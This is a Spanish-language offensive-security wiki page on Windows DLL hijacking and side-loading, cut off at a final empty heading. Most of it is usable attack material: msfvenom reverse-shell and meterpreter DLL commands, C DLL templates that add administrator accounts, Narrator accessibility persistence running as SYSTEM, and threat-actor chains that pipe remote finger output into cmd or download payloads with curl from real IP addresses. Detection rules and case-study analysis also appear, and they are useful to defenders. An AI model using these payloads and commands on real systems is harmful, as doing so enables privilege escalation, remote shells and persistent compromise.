- **`<bypassTrustedAppStrongNames enabled="true"/>`** puede permitir que una aplicación de plena confianza cargue ensamblados sin firmar o modificados sin que falle la validación de nombres seguros.<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`** evita las redirecciones de las directivas del editor hacia ensamblados más recientes.<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** hace que la selección del entorno de ejecución sea más determinista.<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** es especialmente interesante porque el **CLR desactiva su propia visibilidad mediante ETW** desde la configuración, en lugar de que el implante modifique `EtwEventWrite` en memoria.

Patrón operativo observado en campañas recientes:
- La etapa 1 deposita `setup.exe`, `setup.exe.config` y ensamblados locales.
- La etapa 2 los copia en una carpeta de **actualizaciones de AppData** verosímil, cambia el nombre del host por uno como `update.exe` y vuelve a iniciarlo mediante una **tarea programada**.
- La etapa 3 verifica el contexto de ejecución (por ejemplo, que el proceso padre sea `svchost.exe` de Task Scheduler) antes de cargar la DLL o la exportación final del RAT.

Ideas para la detección:
- **Ejecutables .NET** firmados o legítimos por otros motivos que se ejecutan con archivos **`.config`** sospechosos junto a ellos en ubicaciones donde el usuario puede escribir.
- Archivos `.config` que contienen **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`** o **`etwEnable enabled="false"`**.
- Tareas programadas que vuelven a iniciar binarios de actualización renombrados desde **`%LOCALAPPDATA%`** o desde directorios `\bin\update\` específicos de la aplicación.
- Cadenas de procesos padre e hijo en las que una tarea programada inicia un host .NET de confianza que carga de inmediato ensamblados ajenos al proveedor desde su propio directorio.

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Excepciones al orden de búsqueda de DLL según la documentación de Windows

La documentación de Windows señala ciertas excepciones al orden estándar de búsqueda de DLL:

- Cuando se encuentra una **DLL que tiene el mismo nombre que otra ya cargada en memoria**, el sistema omite la búsqueda habitual. En su lugar, comprueba si hay una redirección y un manifiesto antes de recurrir a la DLL que ya está en memoria. **En este caso, el sistema no busca la DLL**.
- Si la DLL se reconoce como una **DLL conocida** para la versión actual de Windows, el sistema utiliza su versión de esa DLL conocida, junto con cualquiera de sus DLL dependientes, **sin realizar la búsqueda**. La clave de registro **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** contiene una lista de estas DLL conocidas.
- Si una **DLL tiene dependencias**, la búsqueda de esas DLL dependientes se realiza como si se hubieran indicado únicamente por sus **nombres de módulo**, independientemente de que la DLL inicial se haya identificado mediante una ruta completa.

### <span class="translation-source-anchor" id="escalating-privileges"></span>Escalada de privilegios

**Requisitos**:

- Identificar un proceso que se ejecute o vaya a ejecutarse con **privilegios diferentes** (movimiento horizontal o lateral) y al que **le falte una DLL**.
- Asegurarse de tener **permisos de escritura** en algún **directorio** en el que se **buscará** la **DLL**. Esta ubicación podría ser el directorio del ejecutable o un directorio de la ruta de búsqueda del sistema.

Estos requisitos previos son poco frecuentes de forma predeterminada: los ejecutables con privilegios no suelen tener dependencias de DLL ausentes, y los usuarios estándar normalmente no pueden escribir en los directorios de la ruta de búsqueda del sistema. Aun así, los entornos mal configurados pueden presentar ambas condiciones.\
Si se cumplen los requisitos, consulta el proyecto [UACME](https://github.com/hfiref0x/UACME). Aunque su objetivo principal es eludir UAC, contiene PoC de secuestro de DLL para versiones específicas de Windows que a menudo pueden adaptarse al directorio con permisos de escritura que encontraste.

Ten en cuenta que puedes **comprobar tus permisos en una carpeta** haciendo lo siguiente:<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

Y **comprueba los permisos de todas las carpetas incluidas en PATH**:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

También puedes comprobar las importaciones de un ejecutable y las exportaciones de una dll con:

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

Para obtener una guía completa sobre cómo **aprovechar el secuestro de DLL para escalar privilegios** cuando se tienen permisos de escritura en una **carpeta del PATH del sistema**, consulta:


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>Herramientas automatizadas

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)comprobará si tienes permisos de escritura en alguna carpeta del PATH del sistema.\
Otras herramientas automatizadas interesantes para descubrir esta vulnerabilidad son las **funciones de PowerSploit**: _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ y _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>Ejemplo

Si encuentras un escenario explotable, una de las cosas más importantes para aprovecharlo con éxito es **crear una DLL que exporte al menos todas las funciones que el ejecutable importará de ella**. En cualquier caso, ten en cuenta que el secuestro de DLL resulta útil para [escalar del nivel de integridad Medium al nivel High **(eludiendo UAC)**](../../authentication-credentials-uac-and-efs/index.html#uac) o de[ **integridad High a SYSTEM**](../index.html#from-high-integrity-to-system)**.** Puedes encontrar un ejemplo de **cómo crear una DLL válida** en este estudio sobre secuestro de DLL centrado en su uso para la ejecución: [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows)**.**\
Además, en la **siguiente secció**n encontrarás algunos **códigos básicos de DLL** que pueden servir como **plantillas** o para crear una **DLL que exporte funciones no requeridas**.

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**Creación y compilación de DLL**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**Creación de proxies de DLL**

Básicamente, un **proxy de DLL** es una DLL capaz de **ejecutar tu código malicioso al cargarse**, pero también de **exponer** las funciones esperadas y **funcionar** como **se espera**, **reenviando todas las llamadas a la biblioteca real**.

Con la herramienta [**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) o [**Spartacus**](https://github.com/Accenture/Spartacus) puedes **indicar un ejecutable y seleccionar la biblioteca** para la que quieres crear un proxy y **generar una DLL proxy**, o **indicar la DLL** y **generar una DLL proxy**.

### **Meterpreter**

**Obtener una shell inversa (x64):**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Obtén un meterpreter (x86):**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Crear un usuario (x86; no encontré una versión x64):**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>La tuya

En muchos casos, la DLL que compiles debe **exportar todas las funciones importadas por el proceso víctima**. Si falta una exportación necesaria, el binario no puede resolverla y el exploit falla.

<details>
<summary>Plantilla de DLL en C (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>Ejemplo de DLL en C++ con creación de usuario</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>DLL alternativa en C con punto de entrada para el hilo</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>DLL NativeAOT con inicialización activada por una exportación

Una **biblioteca compartida .NET NativeAOT autónoma** puede utilizarse como la DLL nativa colocada sin implementar un `DllMain` explícito. Exporte métodos C# estáticos con `[UnmanagedCallersOnly(EntryPoint = "...")]`; cuando el proceso anfitrión nativo llama a uno de estos puntos de entrada generados por el compilador, NativeAOT inicializa el módulo y se ejecuta un método `[ModuleInitializer]` antes del cuerpo del método C# exportado. El archivo generado no requiere que se haya instalado por separado un entorno de ejecución de .NET.<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

La DLL debe tener los **nombres de exportación y las firmas compatibles con la ABI** que realmente utiliza el proceso anfitrión seleccionado. Puede que basten implementaciones mínimas para activar la inicialización, pero la ausencia de exportaciones puede impedir la carga y una firma incorrecta puede corromper la llamada. Enumere las importaciones del proceso anfitrión y valide el resultado con `dumpbin /exports payload.dll` antes de cambiar el nombre del archivo generado por el nombre de la dependencia que espera el proceso anfitrión.<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>DLL exportada mínima con NativeAOT</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

Configura el proyecto como una biblioteca compartida nativa de Windows y autónoma:<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

Coloque la DLL renombrada junto al ejecutable vulnerable copiado e inicie el programa anfitrión por la ruta de código que llama a la exportación compatible. Este enfoque de inicialización evita realizar trabajo complejo directamente en `DllMain`, pero las condiciones previas para la carga lateral no cambian: el cargador debe resolver la dependencia por nombre, seleccionar el directorio de la aplicación y no resolverla antes mediante KnownDLLs, un módulo ya cargado, una redirección SxS o los indicadores restrictivos de `LOAD_LIBRARY_SEARCH_*`.<sup>[[26]](#references)[[30]](#references)</sup>

Para ver plantillas nativas convencionales, consulte [payloads de C para Windows](../windows-c-payloads.md). Una primera etapa cargada lateralmente puede realizar posteriormente [process hollowing](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe), pero esa es una técnica de inyección independiente, no parte de la resolución de la DLL.

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>Detección: cargas de bibliotecas con suplantación de DLL

Elastic Defend 9.5.0 añade `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"` a un evento de carga de biblioteca cuando el archivo cargado no está firmado por Microsoft y su nombre coincide con alguno del inventario de nombres de DLL de Windows o del sistema almacenado en caché por Elastic. Esto traslada al sensor del endpoint el análisis del inventario de nombres de archivo, la ubicación en el sistema y la firma; por tanto, la EQL principal puede reducirse a:<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

Trate los datos de enriquecimiento como un indicio valioso para profundizar la investigación, no como una prueba por sí solos. La confianza aumenta cuando un proceso anfitrión firmado carga la DLL desde su propio directorio **en el que el usuario puede escribir**, la DLL no está firmada o no es de confianza, y `dll.Ext.relative_file_creation_time` muestra que se creó poco antes de cargarse. Limite las exclusiones a la combinación exacta de editor + proceso anfitrión + ruta de instalación; no excluya globalmente un nombre de DLL coincidente, porque los instaladores y las aplicaciones legítimos pueden incluir bibliotecas privadas con nombres similares a los del sistema.<sup>[[26]](#references)</sup>

En los sensores que no disponen de esos datos de enriquecimiento, aproxime este comportamiento correlacionando un nombre de DLL coincidente con una ruta de carga ajena al sistema, una firma de Microsoft ausente o no fiable y un intervalo breve entre la creación del archivo y su carga. Esto requiere un inventario actualizado de nombres de DLL y exclusiones específicas para `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS` y otras rutas de despliegue aprobadas.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>Caso práctico: secuestro de la DLL de localización de OneCore TTS por Narrator (accesibilidad/tecnologías de asistencia)

Windows Narrator.exe sigue buscando, al iniciarse, una DLL de localización predecible y específica del idioma, cuyo secuestro puede permitir la ejecución de código arbitrario y la persistencia.<sup>[[7]](#references)</sup>

Datos clave
- Ruta de búsqueda (versiones actuales): `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US).
- Ruta heredada (versiones anteriores): `%windir%\System32\speech\engine\tts\msttslocenus.dll`.
- Si existe una DLL controlada por el atacante en la ruta de OneCore y este puede escribir en ella, se carga y `DllMain(DLL_PROCESS_ATTACH)` se ejecuta. No se requieren funciones exportadas.

Detección con Procmon
- Filtro: `Process Name is Narrator.exe` y `Operation is Load Image` o `CreateFile`.
- Inicie Narrator y observe el intento de carga desde la ruta anterior.

DLL mínima
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

Silencio de OPSEC
- Un secuestro ingenuo hará que la interfaz de usuario emita señales o llame la atención. Para mantener el sigilo, al producirse el attach, enumera los hilos de Narrator, abre el hilo principal (`OpenThread(THREAD_SUSPEND_RESUME)`) y aplícale `SuspendThread`; continúa en tu propio hilo. Consulta la PoC para ver el código completo.<sup>[[8]](#references)</sup>

Activación y persistencia mediante la configuración de Accesibilidad
- Contexto de usuario (HKCU): `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SYSTEM (HKLM): `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Con la configuración anterior, al iniciar Narrator se carga la DLL implantada. En el escritorio seguro (pantalla de inicio de sesión), pulsa CTRL+WIN+ENTER para iniciar Narrator; tu DLL se ejecuta como SYSTEM en el escritorio seguro.

Ejecución como SYSTEM activada mediante RDP (movimiento lateral)
- Permite la capa de seguridad RDP clásica: `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- Conéctate al equipo mediante RDP y, en la pantalla de inicio de sesión, pulsa CTRL+WIN+ENTER para iniciar Narrator; tu DLL se ejecuta como SYSTEM en el escritorio seguro.
- La ejecución se detiene cuando se cierra la sesión RDP: inyecta o migra rápidamente.

Bring Your Own Accessibility (BYOA)
- Puedes clonar una entrada del registro de una herramienta de accesibilidad (AT) integrada (p. ej., CursorIndicator), editarla para que apunte a un binario o una DLL arbitrarios, importarla y, después, establecer `configuration` con el nombre de esa AT. Esto permite ejecutar código arbitrario a través del marco de Accesibilidad.

Notas
- Escribir en `%windir%\System32` y cambiar valores de HKLM requiere derechos de administrador.
- Toda la lógica de la carga útil puede residir en `DLL_PROCESS_ATTACH`; no se necesitan exportaciones.

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>Caso práctico: CVE-2025-1729 - Escalada de privilegios mediante TPQMAssistant.exe

Este caso demuestra un **secuestro de DLL fantasma** en TrackPoint Quick Menu de Lenovo (`TPQMAssistant.exe`), identificado como **CVE-2025-1729**.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>Detalles de la vulnerabilidad

- **Componente**: `TPQMAssistant.exe` ubicado en `C:\ProgramData\Lenovo\TPQM\Assistant\`.
- **Tarea programada**: `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` se ejecuta diariamente a las 9:30 a. m. en el contexto del usuario que ha iniciado sesión.
- **Permisos del directorio**: `CREATOR OWNER` puede escribir en él, lo que permite a los usuarios locales depositar archivos arbitrarios.
- **Comportamiento de búsqueda de DLL**: Intenta cargar `hostfxr.dll` primero desde su directorio de trabajo y registra "NAME NOT FOUND" si no la encuentra, lo que indica que la búsqueda en el directorio local tiene prioridad.

### <span class="translation-source-anchor" id="exploit-implementation"></span>Implementación del exploit

Un atacante puede colocar una DLL `hostfxr.dll` maliciosa y mínima en el mismo directorio y aprovechar la ausencia de la DLL para ejecutar código en el contexto del usuario:

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>Flujo del ataque

1. Como usuario estándar, coloca `hostfxr.dll` en `C:\ProgramData\Lenovo\TPQM\Assistant\`.
2. Espera a que la tarea programada se ejecute a las 9:30 a. m. en el contexto del usuario actual.
3. Si un administrador tiene una sesión iniciada cuando se ejecuta la tarea, la DLL maliciosa se ejecuta en la sesión del administrador con un nivel de integridad medio.
4. Encadena técnicas estándar de evasión de UAC para pasar de un nivel de integridad medio a privilegios de SYSTEM.

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>Caso de estudio: dropper con CustomAction de MSI + carga lateral de DLL mediante un ejecutable firmado (wsc_proxy.exe)

Los actores de amenazas suelen combinar droppers basados en MSI con la carga lateral de DLL para ejecutar payloads en un proceso firmado y de confianza.<sup>[[10]](#references)</sup>

Resumen de la cadena
- El usuario descarga un MSI. Una CustomAction se ejecuta de forma silenciosa durante la instalación mediante la interfaz gráfica (por ejemplo, LaunchApplication o una acción de VBScript) y reconstruye la siguiente fase a partir de recursos incrustados.
- El dropper escribe un EXE legítimo y firmado y una DLL maliciosa en el mismo directorio (par de ejemplo: wsc_proxy.exe firmado por Avast + wsc.dll controlada por el atacante).
- Cuando se inicia el EXE firmado, el orden de búsqueda de DLL de Windows carga primero wsc.dll desde el directorio de trabajo, lo que ejecuta el código del atacante en un proceso firmado (ATT&CK T1574.001).

Análisis del MSI (qué buscar)
- Tabla CustomAction:
  - Busca entradas que ejecuten archivos ejecutables o VBScript. Ejemplo de patrón sospechoso: LaunchApplication ejecuta un archivo incrustado en segundo plano.
  - En Orca (Microsoft Orca.exe), examina las tablas CustomAction, InstallExecuteSequence y Binary.
- Payloads incrustados o divididos en el CAB del MSI:
  - Extracción administrativa: msiexec /a package.msi /qb TARGETDIR=C:\out
  - O usa lessmsi: lessmsi x package.msi C:\out
  - Busca varios fragmentos pequeños que una CustomAction de VBScript concatene y descifre. Flujo habitual:

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

Carga lateral práctica con wsc_proxy.exe
- Coloca estos dos archivos en la misma carpeta:
  - wsc_proxy.exe: ejecutable legítimo firmado (Avast). El proceso intenta cargar wsc.dll por nombre desde su directorio.
  - wsc.dll: DLL del atacante. Si no se requieren exportaciones específicas, DllMain puede ser suficiente; de lo contrario, crea una DLL proxy y redirige las exportaciones necesarias a la biblioteca auténtica mientras ejecutas el payload en DllMain.
- Crea un payload mínimo para la DLL:

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- Para los requisitos de exportación, usa un framework de proxy (p. ej., DLLirant/Spartacus) para generar una DLL de reenvío que también ejecute tu payload.

- Esta técnica depende de cómo el binario anfitrión resuelve los nombres de las DLL. Si el anfitrión usa rutas absolutas u opciones de carga segura (p. ej., LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories), el secuestro puede fallar.
- KnownDLLs, SxS y las exportaciones reenviadas pueden influir en el orden de prioridad y deben tenerse en cuenta al seleccionar el binario anfitrión y el conjunto de exportaciones.

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>Tríadas de archivos firmados y payloads cifrados (estudio de caso de ShadowPad)

Check Point describió cómo Ink Dragon despliega ShadowPad mediante una **tríada de tres archivos** para camuflarse como software legítimo mientras mantiene cifrado en disco el payload principal:<sup>[[12]](#references)</sup>

1. **EXE anfitrión firmado** – se aprovechan ejecutables de proveedores como AMD, Realtek o NVIDIA (`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`). Los atacantes renombran el ejecutable para que parezca un binario de Windows (por ejemplo, `conhost.exe`), pero la firma Authenticode sigue siendo válida.
2. **DLL de carga maliciosa** – se coloca junto al EXE con un nombre esperado (`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`). La DLL suele ser un binario MFC ofuscado con el framework ScatterBrain; su única función es localizar el archivo cifrado, descifrarlo y mapear ShadowPad de forma reflectiva.
3. **Archivo con el payload cifrado** – suele almacenarse como `<name>.tmp` en el mismo directorio. Después de mapear en memoria el payload descifrado, la DLL de carga elimina el archivo TMP para destruir las pruebas forenses.

Notas sobre las técnicas operativas:

* Renombrar el EXE firmado (manteniendo el `OriginalFileName` original en la cabecera PE) permite hacerlo pasar por un binario de Windows sin perder la firma del proveedor; por tanto, imita la práctica de Ink Dragon de colocar binarios con apariencia de `conhost.exe` que en realidad son utilidades de AMD/NVIDIA.
* Como el ejecutable sigue siendo de confianza, para sortear la mayoría de los controles basados en listas de aplicaciones permitidas solo necesitas colocar tu DLL maliciosa junto a él. Céntrate en personalizar la DLL de carga; por lo general, el ejecutable anfitrión firmado puede ejecutarse sin modificaciones.
* El descifrador de ShadowPad espera que el archivo TMP esté junto a la DLL de carga y que se pueda escribir en él para poner a cero su contenido después de mapearlo. Mantén el directorio con permisos de escritura hasta que se cargue el payload; una vez que esté en memoria, el archivo TMP puede eliminarse sin comprometer la seguridad operativa.

### <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>Stager LOLBAS y cadena de sideloading de archivos comprimidos por etapas (finger → tar/curl → WMI)

Los operadores combinan el sideloading de DLL con LOLBAS para que el único artefacto personalizado en disco sea la DLL maliciosa situada junto al EXE de confianza:<sup>[[1]](#references)</sup>

- **Cargador de comandos remotos (Finger):** PowerShell, ejecutado de forma oculta, inicia `cmd.exe /c`, obtiene comandos de un servidor Finger y los envía mediante una tubería a `cmd`:

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host` obtiene texto de TCP/79; `| cmd` ejecuta la respuesta del servidor, lo que permite a los operadores cambiar la segunda etapa desde el servidor.

- **Descarga/extracción integrada:** Descarga un archivo comprimido con una extensión aparentemente inofensiva, lo descomprime y coloca el ejecutable objetivo de la carga lateral junto con la DLL en una carpeta `%LocalAppData%` aleatoria:

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` oculta el progreso y sigue las redirecciones; `tar -xf` utiliza el tar integrado de Windows.

- **Inicio mediante WMI/CIM:** Inicia el EXE mediante WMI para que la telemetría muestre un proceso creado por CIM mientras carga la DLL ubicada junto a él:

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - Funciona con binarios que prefieren DLL locales (p. ej., `intelbq.exe`, `nearby_share.exe`); la carga útil (p. ej., Remcos) se ejecuta bajo el nombre de confianza.

- **Detección:** Generar una alerta sobre `forfiles` cuando `/p`, `/m` y `/c` aparezcan juntos; es poco habitual fuera de los scripts de administración.


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>Caso de estudio: dropper NSIS + carga lateral de Bitdefender Submission Wizard (Chrysalis)

Una intrusión reciente de Lotus Blossom se aprovechó de una cadena de actualizaciones de confianza para distribuir un dropper empaquetado con NSIS que preparaba una carga lateral de DLL y cargas útiles que se ejecutaban por completo en memoria.<sup>[[13]](#references)</sup>

Secuencia de técnicas
- `update.exe` (NSIS) crea `%AppData%\Bluetooth`, lo marca como **HIDDEN**, deposita una copia de Bitdefender Submission Wizard renombrada como `BluetoothService.exe`, un `log.dll` malicioso y un bloque cifrado `BluetoothService`; después, inicia el EXE.
- El EXE anfitrión importa `log.dll` y llama a `LogInit`/`LogWrite`. `LogInit` carga el bloque mediante mmap; `LogWrite` lo descifra con un flujo personalizado basado en LCG (constantes **0x19660D** / **0x3C6EF35F**, material de clave derivado de un hash anterior), sobrescribe el búfer con shellcode en texto claro, libera los recursos temporales y salta a él.
- Para evitar una IAT, el cargador resuelve las API calculando hashes de los nombres exportados mediante **FNV-1a con base 0x811C9DC5 + primo 0x1000193**; después aplica una mezcla de bits al estilo Murmur (**0x85EBCA6B**) y compara los resultados con hashes objetivo que incorporan un valor de salt.

Shellcode principal (Chrysalis)
- Descifra un módulo principal de tipo PE repitiendo operaciones de suma/XOR/resta con la clave `gQ2JR&9;` durante cinco pasadas; después carga dinámicamente `Kernel32.dll` → `GetProcAddress` para completar la resolución de importaciones.
- Reconstruye las cadenas de nombres de DLL en tiempo de ejecución mediante transformaciones de rotación de bits/XOR carácter por carácter; después carga `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32`.
- Utiliza un segundo mecanismo de resolución que recorre la **PEB → InMemoryOrderModuleList**, analiza cada tabla de exportaciones en bloques de 4 bytes con una mezcla al estilo Murmur y solo recurre a `GetProcAddress` si no encuentra el hash.

Configuración integrada y C2
- La configuración se encuentra dentro del archivo `BluetoothService` depositado, en el **desplazamiento 0x30808** (tamaño **0x980**), y se descifra mediante RC4 con la clave `qwhvb^435h&*7`, lo que revela la URL de C2 y el User-Agent.
- Las señales periódicas construyen un perfil del host delimitado por puntos, anteponen la etiqueta `4Q` y después lo cifran mediante RC4 con la clave `vAuig34%^325hGV` antes de `HttpSendRequestA` a través de HTTPS. Las respuestas se descifran mediante RC4 y se procesan según una etiqueta (`4T` shell, `4V` ejecución de procesos, `4W/4X` escritura de archivos, `4Y` lectura/exfiltración, `4\\` desinstalación, `4` enumeración de unidades/archivos y casos de transferencia por fragmentos).
- El modo de ejecución depende de los argumentos de línea de comandos: sin argumentos = instala persistencia (servicio/clave Run) que apunta a `-i`; `-i` vuelve a iniciarse a sí mismo con `-k`; `-k` omite la instalación y ejecuta la carga útil.

Cargador alternativo observado
- La misma intrusión depositó Tiny C Compiler y ejecutó `svchost.exe -nostdlib -run conf.c` desde `C:\ProgramData\USOShared\`, con `libtcc.dll` junto a él. El código fuente C proporcionado por el atacante contenía shellcode; se compiló y ejecutó en memoria sin escribir un PE en el disco. Reprodúzcalo con:

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- Esta fase de compilación y ejecución basada en TCC importaba `Wininet.dll` en tiempo de ejecución y obtenía shellcode de segunda fase desde una URL codificada de forma fija, lo que proporcionaba un loader flexible que se hacía pasar por una ejecución del compilador.

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>Carga lateral mediante un proceso anfitrión firmado con proxy de exportaciones y bloqueo del hilo principal

